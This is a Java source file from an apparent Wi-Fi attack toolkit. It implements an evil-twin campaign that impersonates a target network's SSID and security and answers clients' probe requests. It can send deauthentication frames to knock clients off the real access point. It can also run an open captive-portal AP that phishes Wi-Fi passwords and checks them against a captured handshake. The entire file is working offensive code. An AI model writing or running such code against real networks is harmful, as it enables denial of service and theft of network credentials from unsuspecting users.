package opx.wifi.engine.attacks;

import opx.wifi.engine.AccessPoint;
import opx.wifi.engine.ScanBook;
import opx.wifi.engine.chips.WifiChip;
import opx.wifi.engine.dot11.Ie;
import opx.wifi.engine.dot11.Mac;
import opx.wifi.engine.dot11.Frame;
import opx.wifi.engine.portal.UserspaceAp;

import org.json.JSONObject;

import java.io.IOException;
import java.util.ArrayList;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Set;

/**
 * A twin of the target's network: the same name and security on a radio we control, so a client
 * that comes looking associates with us. With the portal on, we host an open AP with our own
 * DHCP, DNS and HTTP page, and every password a client types is checked against the captured
 * handshake.
 */
public final class EvilTwin extends Campaign {

    private final ScanBook book;
    private final boolean portal;
    private final long beaconGap;
    private final Set<String> probing = new LinkedHashSet<>();
    private volatile UserspaceAp.Verifier verifier;
    private volatile UserspaceAp ap;

    public EvilTwin(WifiChip chip, String bssid, JSONObject options, ScanBook book,
                    boolean portal) {
        super(chip, bssid, options);
        this.book = book;
        this.portal = portal;
        this.beaconGap = Math.max(20, options.optLong("beacon_gap", 100));
    }

    /** The vault check a password submitted on the portal is run against. */
    public void setVerifier(UserspaceAp.Verifier verifier) {
        this.verifier = verifier;
    }

    @Override
    public String kind() {
        return portal ? "captive" : "eviltwin";
    }

    /** A station asked for this network by name; answer it once. */
    public void offerProbe(byte[] station) {
        String text = Mac.text(station);
        synchronized (probing) {
            if (probing.size() < 64) probing.add(text);
        }
    }

    /** Every frame the radio hears, for the open portal AP when it is running. */
    public void onFrame(byte[] mpdu) {
        UserspaceAp running = ap;
        if (running != null) running.onFrame(mpdu);
    }

    @Override
    protected void run(Events events) throws Exception {
        AccessPoint target = book.get(bssid);
        String ssid = target == null || target.ssid.isEmpty() ? options.optString("ssid") : target.ssid;
        if (ssid == null || ssid.isEmpty()) {
            log(events, "the network has no name to twin yet; scan it first");
            return;
        }
        int channel = target != null && target.channel > 0 ? target.channel : options.optInt("channel", 6);
        chip.setChannel(channel);

        byte[] twin = Mac.randomClient();
        twin[0] = (byte) ((twin[0] & 0xFC) | 0x02);          // locally administered, unicast
        String twinText = Mac.text(twin);

        if (portal) {
            runPortal(events, ssid, channel, twin, twinText);
            return;
        }

        byte[] rsn = target == null ? Ie.GENERIC_RSN : Ie.forcePskAkm(target.rsnIe, false);
        boolean privacy = rsn != null;
        if (rsn == null) rsn = Ie.GENERIC_RSN;

        log(events, "twin '" + ssid + "' on channel " + channel + " as " + twinText);

        int rounds = Math.max(1, options.optInt("rounds", 600));
        int csaChannel = options.optInt("csa_channel", 0);
        boolean punt = options.optBoolean("punt", false);
        if (csaChannel > 0 && csaChannel != channel) {
            log(events, "announcing a move to channel " + csaChannel);
        }
        for (int round = 1; round <= rounds && !shouldStop(); round++) {
            if (punt && round % 10 == 0) {
                // Send the real AP's clients away; the twin answers when they look again.
                chip.transmit(Frame.deauthAll(Mac.of(bssid), 7));
            }
            if (csaChannel > 0 && csaChannel != channel) {
                chip.transmit(Frame.csaBeacon(twin, ssid, channel, rsn, 100, privacy,
                        csaChannel, 3));
            } else {
                chip.transmit(Frame.beacon(twin, ssid, channel, rsn, 100, privacy));
            }
            List<String> waiting;
            synchronized (probing) {
                waiting = new ArrayList<>(probing);
                probing.clear();
            }
            for (String station : waiting) {
                chip.transmit(Frame.probeResponse(twin, Mac.of(station), ssid, channel, rsn, privacy));
            }
            if (round % 20 == 0) {
                progress(events, Math.min(99, (round * 100) / rounds), waiting.size() + " answers");
            }
            sleep(beaconGap);
        }
        log(events, "twin stopped");
    }

    /**
     * The open AP with the captive portal: DHCH, DNS and HTTP are answered in user space by
     * {@link UserspaceAp}; the campaign only keeps the log and the submit check wired.
     */
    private void runPortal(Events events, String ssid, int channel, byte[] twin, String twinText) {
        String templatePath = options.optString("template_path");
        String successPath = options.optString("success_path");
        String portalHtml = UserspaceAp.preparePortalHtml(UserspaceAp.readHtml(templatePath), ssid);
        String successHtml = UserspaceAp.readHtml(successPath);

        UserspaceAp.Radio radio = new UserspaceAp.Radio() {
            @Override
            public void transmit(byte[] frame) throws IOException {
                chip.transmit(frame);
            }

            @Override
            public byte[] mac() {
                return twin;
            }
        };
        UserspaceAp.Verifier check = verifier;
        UserspaceAp.Verifier wrapped = password -> {
            boolean ok = false;
            if (check != null) {
                try {
                    ok = check.verify(password);
                } catch (Exception ignored) {
                    ok = false;
                }
            }
            JSONObject found = event("portal_credentials");
            try {
                JSONObject fields = new JSONObject();
                fields.put("password", password);
                found.put("bssid", bssid).put("twin", twinText)
                        .put("fields", fields).put("ok", ok);
            } catch (Exception ignored) {
                // Strings and a boolean only.
            }
            events.emit(found);
            JSONObject verdict = event("psk_verified");
            try {
                verdict.put("ok", ok);
            } catch (Exception ignored) {
                // A plain boolean.
            }
            events.emit(verdict);
            return ok;
        };

        UserspaceAp running = new UserspaceAp(radio, twin, ssid, channel, null,
                portalHtml, successHtml, wrapped, line -> log(events, line));
        ap = running;
        log(events, "twin '" + ssid + "' on channel " + channel + " as " + twinText);
        try {
            running.start();
            long nextReport = System.currentTimeMillis() + 20_000L;
            while (!shouldStop() && running.isRunning()) {
                sleep(1000);
                if (!running.failReason().isEmpty()) {
                    log(events, "AP failed: " + running.failReason());
                    break;
                }
                if (System.currentTimeMillis() >= nextReport) {
                    nextReport = System.currentTimeMillis() + 20_000L;
                    progress(events, 50, "AP '" + ssid + "' on channel " + channel);
                }
            }
            if (running.matched()) log(events, "portal password matched the handshake");
        } finally {
            ap = null;
            running.stop();
        }
        log(events, "portal stopped");
    }

    @Override
    public void stop() {
        super.stop();
        UserspaceAp running = ap;
        ap = null;
        if (running != null) running.stop();
    }

    /** Lower-case hex of a submission's fields, for the vault line. */
    public static String describe(Map<String, String> fields) {
        StringBuilder text = new StringBuilder();
        for (Map.Entry<String, String> entry : fields.entrySet()) {
            if (text.length() > 0) text.append('&');
            text.append(entry.getKey()).append('=').append(entry.getValue());
        }
        return text.toString().toLowerCase(Locale.US);
    }
}
